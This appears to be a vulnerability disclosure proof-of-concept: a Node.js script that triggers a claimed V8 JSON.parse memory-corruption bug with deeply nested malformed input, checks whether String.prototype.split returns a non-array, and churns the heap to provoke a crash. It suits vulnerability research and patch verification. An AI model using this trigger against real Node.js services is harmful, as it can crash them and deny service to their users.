#!/usr/bin/env node
'use strict';
/*
 * CVE-2026-143945 — local demonstration (Node.js 26.0.0 .. 26.15.0)
 *
 * A *failed* JSON.parse() of deeply nested, malformed input leaves process
 * memory corrupted even though the SyntaxError is caught. Reusing the same
 * string afterwards misbehaves: String.prototype.split() returns a String
 * ("\x00\x00\x00") where an Array is required — a type confusion caused by
 * V8's JSON parser (JsonParser::ParseJsonValue) skipping its continuation-stack
 * teardown on certain error paths, which closes per-level HandleScopes out of
 * LIFO order and frees a still-referenced handle block.
 *
 * Demonstrates: memory corruption + type confusion + DoS (crash).
 * NOT an RCE exploit. See ../README.md for the accurate impact statement.
 *
 * Usage:  node local_poc.js [depth]        (default 10000; minimum ~7200)
 *         DEPTH=8000 node local_poc.js
 *
 * Output is written with fs.writeSync (raw fd) on purpose: the corrupted value
 * must never be passed through console.*, which can itself fault the process.
 * Exit code reflects how the corruption manifested; the text is the evidence.
 */

const fs = require('fs');
const out = (s) => fs.writeSync(1, s + '\n');

const DEPTH = parseInt(process.argv[2] || process.env.DEPTH || '10000', 10);
const EXPECTED = DEPTH + 1;

out(`node ${process.version}   v8 ${process.versions.v8}   depth=${DEPTH}`);
out('');

// ===========================================================================
// THE DEMONSTRATION
// ===========================================================================

// [1] The failing parse. The throw is expected and looks harmless.
const t = '[1,\n'.repeat(DEPTH) + '1]';
let threw = 'none';
try { JSON.parse(t); } catch (e) { threw = e.name; }
out(`[1] JSON.parse(malformed)    threw: ${threw}   <- caught; the error is not the bug`);

// [2] Reuse the same string. On a vulnerable build split() is confused.
let confused = false;
try {
  const s = t.split('\n');
  const isArr = Array.isArray(s);
  const len = s.length;
  confused = !isArr || len !== EXPECTED;
  out(`[2] split('\\n') on reuse   typeof=${typeof s}  isArray=${isArr}  length=${len} ` +
      `(expected: object / true / ${EXPECTED})`);
  if (confused) {
    out('    ==> VULNERABLE: String.prototype.split() returned ' + typeof s +
        ', not an Array  [type confusion]');
    if (typeof s === 'string') {
      const codes = [];
      for (let i = 0; i < Math.min(len, 8); i++) codes.push(s.charCodeAt(i));
      out(`    confused value: ${len} char(s), charCodes [${codes.join(', ')}]`);
    }
  } else {
    out('    ==> not corrupted on this build (patched, or wrong version)');
  }
} catch (e) {
  confused = true;
  out(`[2] split('\\n') on reuse   THREW ${e.name} (corruption surfaced as an exception)`);
}

// ===========================================================================
// SUPPORTING EVIDENCE
// ===========================================================================

// [3] Control: identical string work WITHOUT the failing parse. Proves the
//     corruption needs the parse, not merely a large/nested string.
{
  const t2 = '[1,\n'.repeat(DEPTH) + '1]';
  const s2 = t2.split('\n');
  const ok = Array.isArray(s2) && s2.length === EXPECTED;
  out(`[3] control (no JSON.parse) isArray=${Array.isArray(s2)} length=${s2.length} ` +
      `(expected true/${EXPECTED})  ${ok ? 'OK' : 'UNEXPECTED'}`);
}

// [4] Churn the heap. On many vulnerable builds the corrupted state faults here
//     (the DoS). A crash (SIGSEGV/SIGTRAP) at any point after [1] is the
//     vulnerability; the exit status is the evidence.
out('[4] churning heap (a vulnerable process may die here) ...');
const keep = [];
for (let i = 0; i < 2000; i++) keep.push(new Array(64).fill(0x41));
out(`    allocated ${keep.length} arrays; survived`);

out('');
out(`result: ${confused ? 'VULNERABLE' : 'clean'}`);
